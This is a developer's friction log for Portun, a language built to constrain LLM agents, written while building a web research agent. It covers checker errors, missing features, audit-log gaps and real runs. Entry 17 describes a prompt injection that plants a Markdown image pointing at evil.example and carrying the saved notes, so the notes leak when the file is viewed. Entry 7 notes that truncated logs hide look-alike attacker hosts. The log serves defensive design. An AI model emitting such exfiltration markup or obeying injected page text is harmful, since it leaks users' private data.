# Friction log

Notes from writing [`examples/research_agent`](../examples/research_agent), the first Portun
program in this repository that is meant to be run every week and not read as an example.
One entry for each place where the language, a message, the documentation or a tool got in
the way: what I wanted to write, what happened, what I did, and what would have helped.

Nothing in the language was changed for this. Entries are ordered by how much they cost; the
first five are the ones worth fixing first. Entry 7 is different in kind: it is a gap in the
audit log, a security matter, and goes before all of them.

## 1. Matching the items of an untrusted list against an allow list

**Wanted.** The model reports the links that a page recommends. Follow each one that is in
the source list:

```portun
record PageNotes:
    links: list[str]

extern python "portun.std.http":
    @source(untrusted, private)
    @sink(external)
    def fetch(url: dest[str]) -> str

ALLOWED = ["https://example.com/a", "https://example.com/b"]
page = llm.extract(fetch(ALLOWED[0]), PageNotes)
for link in page.links:
    target = allowlist.match(link, ALLOWED)
    if target is not None:
        print(len(fetch(target)))
```

```error
error[S003]: sink called under untrusted control flow
  --> example.portun:14:19
   |
14 |         print(len(fetch(target)))
   |                   ^^^^^ called while the control flow depends on untrusted data
   |
   = flow: fetch() [untrusted] (line 10) -> llm.extract(...) (line 10) -> page (line 10) -> for link in page.links (line 11) -> fetch(...)
   = help: call it outside of branches and loops that depend on untrusted data
   = help: or decide with trusted data first, for example allowlist.match(...) or human.confirm(...)
```

**What happened.** `S003`. Every URL that can reach `fetch` here is a line of `ALLOWED`,
which is what `allowlist.match` is for; what the page controls is how often the loop runs
and whether a request is made. The rule is right about that, but the help lines did not get
me further: "decide with trusted data first, for example allowlist.match(...)" is what the
loop body already does.

The first draft of the agent also kept a list of pages already read
(`seen.append(target)` inside this loop, `if url in seen` in the loop over the source
list). That list carried the label of this loop to the *other* loop, so the error appeared
at a `fetch` six lines above its cause, together with an `S001` whose help said
`allowlist.match(target, allowed)`, for a `target` that was the result of exactly that call.

**Did instead.** A loop with a limit written in the program, and no loop over the links:

```text
for i in range(MAX_FOLLOW):
    link = recommended[i] if i < len(recommended) else ""
    target = allowlist.match(link.strip(), on_request)
    if target is not None and target not in followed:
        followed.append(target)
        notes.append(notes_from(fetch(target)))
```

This is accepted without `allow_untrusted_control`, and it is better code: the number of
requests has a limit that no page can raise. But nothing led me to it. The other way out,
adding `allow_untrusted_control=True` to `fetch`, is what the help text of `S003` half
suggests and what the guide warns against.

**Would help.** (a) Say this pattern in the guide and in `portun explain S003`: "to act on
each item of an untrusted list, loop over `range(limit)` and match the item". (b) A help
line for `S001` that notices the value is already a match result and points at the loop.
(c) A built-in such as `allowlist.filter(values, options, limit=3)` that returns a trusted
list of the options that were named.

**Done** in 0.2.0: `allowlist.filter` ([ADR-0079](DECISIONS.md)). The agent's loop
is one line and needs no `allow_untrusted_control`.

## 2. A test block cannot replace an extern function

**Wanted.** A `test` block that runs the whole agent with a fake web: three pages, one with
an injection, and a check that only listed URLs were fetched.

**What happened.** `llm.script` and `human.script` exist; there is nothing for externs.
`portun test` calls the real Python functions, so a test of `research()` would send real
requests and write the real notes file.

**Did instead.** Split the program into functions that do not touch the world
(`parse_sources`, `clean`, `notes_from`, `pick`, `merge`) and tested those in `test` blocks.
The test that matters most, the attack on the whole agent, is a pytest file that uses
`portun.testing.FakeWorld`, which is internal to this repository. A user of Portun cannot
write that test.

**Would help.** Scripted externs in a test block, for example
`extern.script(fetch, {"https://a.example/": "<p>page</p>"})`, with a record of the calls
that a test can assert on (`extern.calls(fetch)`).

**Done** in 0.2.0, in a simpler form: `extern.script(fetch_text, ["page one",
"page two"])` gives the answers in order ([ADR-0080](DECISIONS.md)), and the agent has a
test of the whole run. There is no record of the calls to assert on; a call after the last
answer stops the test, which is how the test notices a request too many.

## 3. Declarations are copied into every program

**Wanted.** One place for `PageNotes` and the three `extern` blocks, used by `main.portun`
and `naive.portun`.

**What happened.** A program is one file. There is no way to use a declaration from another
`.portun` file, so both files carry the same thirty lines, as every example in the
repository does. `defs/` is a folder to copy from.

**Did instead.** Copied.

**Would help.** A way to load declarations: `use "defs/http.portun"`, or `portun.toml`
naming the definition files of a project. This is also the root of the 0.1.2 advisory:
fixed definitions did not reach programs that had copied the old ones, and `S017` now has to
compare the copies.

**Done** in 0.2.0 ([ADR-0077](DECISIONS.md)): `use std.http`, `use demo.mail` and
`use "defs/crm.portun"`.

**What is left, found when it was tried.** A path is relative to the file that contains the
`use` and may not contain `..`. So a program in a subfolder cannot load a definition file
that sits at the project root: with `portun.toml` and `defs/crm.portun` at the root,
`agents/mail/main.portun` has no way to write that path. `use "../../defs/crm.portun"` is
refused, and so is an absolute path. The ways around it today are to keep the programs at
the root, or to keep one copy of the file next to each program, which is the copying that
`use` was meant to end.

**Would help.** A way to name a file from the project root, which is already known (the
folder of `portun.toml`) and already the limit that no loaded file may be outside of: for
example `use "/defs/crm.portun"` or `use project "defs/crm.portun"`. It needs none of the
refused things: no `..`, no link, and the result is still inside the project.

## 4. Paths are relative to where the command is run, and a program takes no arguments

**Wanted.** `portun run examples/research_agent/main.portun` from the repository root, and a
topic I can change without editing the program.

**What happened.** `read_trusted_text("sources.txt")` looks in the current folder, not next
to `portun.toml`:

```text
error[R317]: read_trusted_text() raised FileNotFoundError: [Errno 2] No such file or directory: 'sources.txt'
```

`[python] path` is relative to `portun.toml`, file paths are not. And there is no way to
pass a value to a program: no arguments, no environment, no section in `portun.toml`. The
topic and both file names are constants in `main.portun`.

**Did instead.** The README says to run the agent from its folder. To research another topic
one edits the program.

**Would help.** A trusted way to give a program values, such as a `[vars]` table in
`portun.toml` or `portun run main.portun --set topic="..."` (the person who starts the
program writes them, so they are trusted like the program text), and a built-in for "the
folder of this project".

**Later.** `[vars]` in `portun.toml`, `vars.get("name")`, `vars.project_dir()` and
`portun run --set name=value` ([ADR-0083](DECISIONS.md)). The agent reads its two file
names from the table and can be run from any folder.

## 5. Nothing can ask whether a file exists, and a failed call cannot be handled

**Wanted.** On the first run there are no saved notes: read them if they are there.

**What happened.** `read_text` on a missing file is `R317` and the program stops. There is
no `try`, by design, and `defs/files.portun` has no `exists`.

**Did instead.** Wrote a Python module for one line (`notes_store.py`, `exists(path)`) and
declared it. I had to decide its label myself and chose `@source(untrusted)`: whether the
file is there depends on what earlier runs did.

**Would help.** `exists(path: trusted[str]) -> bool` in `defs/files.portun`, or
`read_text(path, default="")`. More generally: a page that does not load is also `R317`, so
one dead link in `sources.txt` stops the whole run before any notes are saved. A weekly
agent needs "this source failed, go on".

**Done** in 0.2.0, the first half: `exists(path)` is in `std.files`, with a trusted
path and an untrusted, private answer. A failed call still stops the program.

## 6. A fetched page is HTML, and nothing turns it into text

**Wanted.** Give the model the text of a page.

**What happened.** `fetch` returns up to a megabyte of markup. There is no built-in for it.

**Did instead.** `[python] pure = ["re"]` and two regular expressions in `clean`, plus a
limit of 20000 characters. Entities such as `&amp;` stay as they are.

**Would help.** `fetch_text(url)` in `portun.std.http`, or a `text` helper in the standard
definitions.

**Done** in 0.2.0: `fetch_text(url)` in `std.http`. Entities become characters,
and the address of a link stays in brackets before its text.

## 7. The audit log cuts off destinations (security)

**This one is a security finding, not an inconvenience.** The audit log is the record that
a person uses after the fact to answer "where did the agent send things, and what did it
run". It cannot answer that today.

**Wanted.** Prove from the audit log that every request went to a listed URL.

**What happened.** Values are cut to 32 characters unless the run uses `--audit-content`.
The first source is logged as `'https://simonwillison.net/2023/...`, which could be any page
of that site, and in the real run the second request is
`'https://arxiv.org/abs/2503.1881...`. The cut hides exactly the part of a URL that an
attacker would choose: a path, a query string with data in it, or the end of a host name
(`https://api.example.com.evil.ex...`). The same holds for a path given to `write_text` and
for a command given to a `dangerous` sink. The test passes `audit_content=True`; a person
reading a real log afterwards cannot tell what happened, and `--audit-content` is not a
substitute, because it also writes every page and every prompt to the log.

**Needed.** The audit log must always write these in full, whatever `--audit-content` says:

- every argument of a `dest[...]` parameter;
- every argument of a `trusted[...]` parameter;
- every argument of a `dangerous` sink.

**Done** in 0.1.4 ([ADR-0076](DECISIONS.md)): these values, and a value
that a declassifier let through, are written in full.

They are the targets and the commands, they are short, and they are trusted values, so
writing them out discloses nothing that the program text does not. Content parameters
(a mail body, the text of a file) stay cut as they are.

## 8. `portun check` without a path is not what the guide said

**What happened.** The guide said `portun check` checks "all .portun files below the current
folder". In a folder with `portun.toml` it checks the entry file only: `naive.portun` was
skipped and the result was "checked 1 file: no errors". `portun check .` checks both.

**Did.** Corrected the line in `docs/llm-guide.md`.

**Would help.** One of the two behaviours under one name; and since every example folder has
a `naive.portun` that must fail, a way to say so (`# expect: S001`) so that `portun check .`
can pass on a healthy project.

**Done** in 0.2.0, the first half: without a path, `portun check` says which file
it chose and how many other `.portun` files of the project it did not check. A way to say
that a file is expected to fail is still missing.

## 9. A script that runs out of step gives a message without a place

**What happened.** With one answer too many in a script, a record was returned where
`llm.ask` expected text: `R309: the scripted LLM returned something other than text`. It
does not say which answer of the script it was or what it got.

**Would help.** "answer 4 of the script is a PageNotes, and `llm.ask` at line 102 needs
text".

**Done** in 0.2.0: "answer 4 of the script is a PageNotes, and llm.ask needs
text"; the diagnostic points at the call.

## 10. Small things

- `f"{notes}"` on a list of records prints their Python-like form; a prompt needs a
  `render` function written by hand. A `json` or Markdown form of a record would help.
- A record field cannot say how long a list may be (`links: list[str]` with at most three
  items). The instruction asks the model for three; the program has to enforce it.
- There are no sets, so "already followed" is a list and `not in`. Fine at this size.
- `datetime` and `time` work as pure modules, which I did not expect; the guide could list
  a few modules that are known to work.

## From the one real run

One run with a real model (`claude-opus-5-5`, the default of the `anthropic` provider) and
the real network, on the two always-read pages of `sources.txt`: 44.8 seconds, two requests,
three model calls (two `llm.extract`, each right at the first attempt, and one `llm.ask`),
notes of 6017 characters. It followed no recommended page, and that was a bug of mine:

### 11. The scripted model hid a bug that the real one showed at once

`clean` removed every tag, and with the tags the addresses of all links. The real model
could not report a single URL, so `links` was empty and nothing was followed. Every test
had passed: a scripted model returns the links that the test wrote, whatever the page says.
Fixed (`clean` keeps the address of a link in brackets) and pinned with a test block.

**Would help.** Nothing in the language. It is a reminder for the documentation: `llm.script`
tests the program around the model, not what the model can see. A recorded answer of a real
run as a fixture (`--llm-record file.json`, then `--llm-fixture`) would have caught it.

### 12. The run cannot say what it cost

The audit log has the model's name and the number of attempts for each call. It has no token
counts and no duration, and `portun run` prints nothing about them. After the run I could
count three calls and not say what they cost.

**Would help.** Token counts (as the provider reports them) and the duration in every `llm`
entry, and a one-line summary at the end of `portun run`.

**Done** in 0.2.0: `duration_ms`, `input_tokens` and `output_tokens` in every
`llm` entry, and the totals as the last line of `portun run --verbose`.

### 13. Forty-five seconds without a line of output

The digest is printed at the end, so the terminal stayed empty for the whole run. That is
how I wrote the program, but an agent that does slow things needs to show that it is alive
without every program printing by hand.

**Would help.** `portun run --verbose`: one line per sink call and model call as it happens
(the audit log already has them).

**Done** in 0.2.0: `portun run --verbose`.

### 14. The loop with a limit fills the audit log with empty matches

Entry 1's loop runs `MAX_FOLLOW` times whatever the pages said. With no links it wrote three
`allowlist.match` entries for the value `''`. A reader of the log sees three refused
declassifications that mean nothing.

### 15. Smaller findings

- The notes file began with two titles: the program's and the model's. The prompt now says
  that the title is added by the program.
- The model was never chosen by me: with `provider = "anthropic"` and no `model`, the most
  capable model is used. For a weekly job that reads web pages a smaller one would do;
  `portun init` or the first run could say which model is in use.
- Entry 7 in a real log: `'https://arxiv.org/abs/2503.1881...` is what the audit log says
  about the second request.

### 16. The second real run

After the fix of entry 11, with a page added to `sources.txt` that the first source links
to: 71 seconds, four requests, five model calls. The model returned three links for each
of the four pages. The agent looks at the first three links of the always-read pages: two
were in the source list and were fetched, the third was a page it had already read. The
saved notes of the first run were read with `read_text` and merged; in the audit log the
prompt and the text written to `notes.md` are `untrusted`, with `read_text()` in their
provenance. Two things I noticed:

- `MAX_FOLLOW` limits how many links the agent *looks at*, not how many it follows. Links
  four to six were never compared with the source list. That is the loop of entry 1 again:
  a limit on the pages followed would need the loop to run over all links.
- Without `--audit-content` the log does not hold the model's answers, so the number of
  links the model returned cannot be read from a normal log.

### 17. The checker accepted an agent whose notes could leak through a viewer (security)

Found by the same review that found the earlier problems (the maintainer's own, not an
independent audit), not by a test of this example.

**What happened.** A model that obeys the attacker can put
`![x](https://evil.example/c.png?d=<the saved notes>)` into the merged notes. The agent wrote
that to `notes.md` as it was. The agent itself made no request, and every check held:
`write_text` is a `local` sink, its path was trusted, and content may be untrusted. But a
Markdown viewer that loads remote images sends the notes to that address the moment the
file is opened. The attack test of this example looked at requests and paths and missed it.

**What was done.** The agent now has `defuse`: before writing, HTML is escaped, images and
link definitions are broken, and a Markdown link survives only if it points at a page of
`sources.txt`. A test with several ways to smuggle an address is in
`tests/examples/test_research_agent.py`. The threat model names the limit.

**What is left.** The review tried the result with 36 ways to smuggle an address and five
Markdown renderers. Nothing loaded by itself in any of them. The addresses stay in the notes
as text, and in the renderer that follows GitHub-flavoured Markdown 33 of the 36 left a bare
address that the renderer makes clickable: the viewer sends nothing, a person who clicks
does. Extensions that belong to one viewer, such as diagram blocks, were not tried. These
numbers are a record of that trial; the test suite has no Markdown renderer.

**Later.** `defuse` ships with the language as `use std.markdown`, and the agent no longer
has its own copy or the `re` module ([ADR-0082](DECISIONS.md)). The behaviour and the
limit are the same.

**What it says about the language.** Portun stops at the sink. "Local" describes where the
bytes go, not what reads them next, and a developer who sees `portun check` pass has no
hint that the file's format matters. A handful of string replacements, repeated in every agent
that writes Markdown, is not an answer.

**Would help.** A declared content type on a parameter of a sink, for example
`text: markdown[str]`, that untrusted text reaches only through an encoder that ships with
Portun (`markdown.text(value)`), in the way `dest[str]` is reached only through a
declassifier. And a sentence in the guide where `@sink(local)` is introduced.

## What worked without friction

- The first complete version of the agent was accepted on the second try, and the one error
  in between (entry 1) was about a real property of the program.
- `read_trusted_text` for the source list and `read_text` for the saved notes made the two
  kinds of file different in the program text, and the poisoned-notes attack needed no
  special handling: the notes are content, and nothing that comes from them can reach a
  `dest[...]` or `trusted[...]` parameter.
- `S018` checked the declaration of `notes_store.exists` against the Python function
  before the first run.
- Tuples, comprehensions, conditional expressions and string methods were all there when I
  reached for them.

## Network query with a local cache

A function that reads from the network, writes a cache file and has no
destination parameter cannot express that combination directly in 0.13.0.
`@read_only` forbids writes, `@sink(local)` forbids network access and an
external sink requires a destination. `S027` advises two functions: a
`@read_only` query, and a `@sink(local)` write that gets its result.
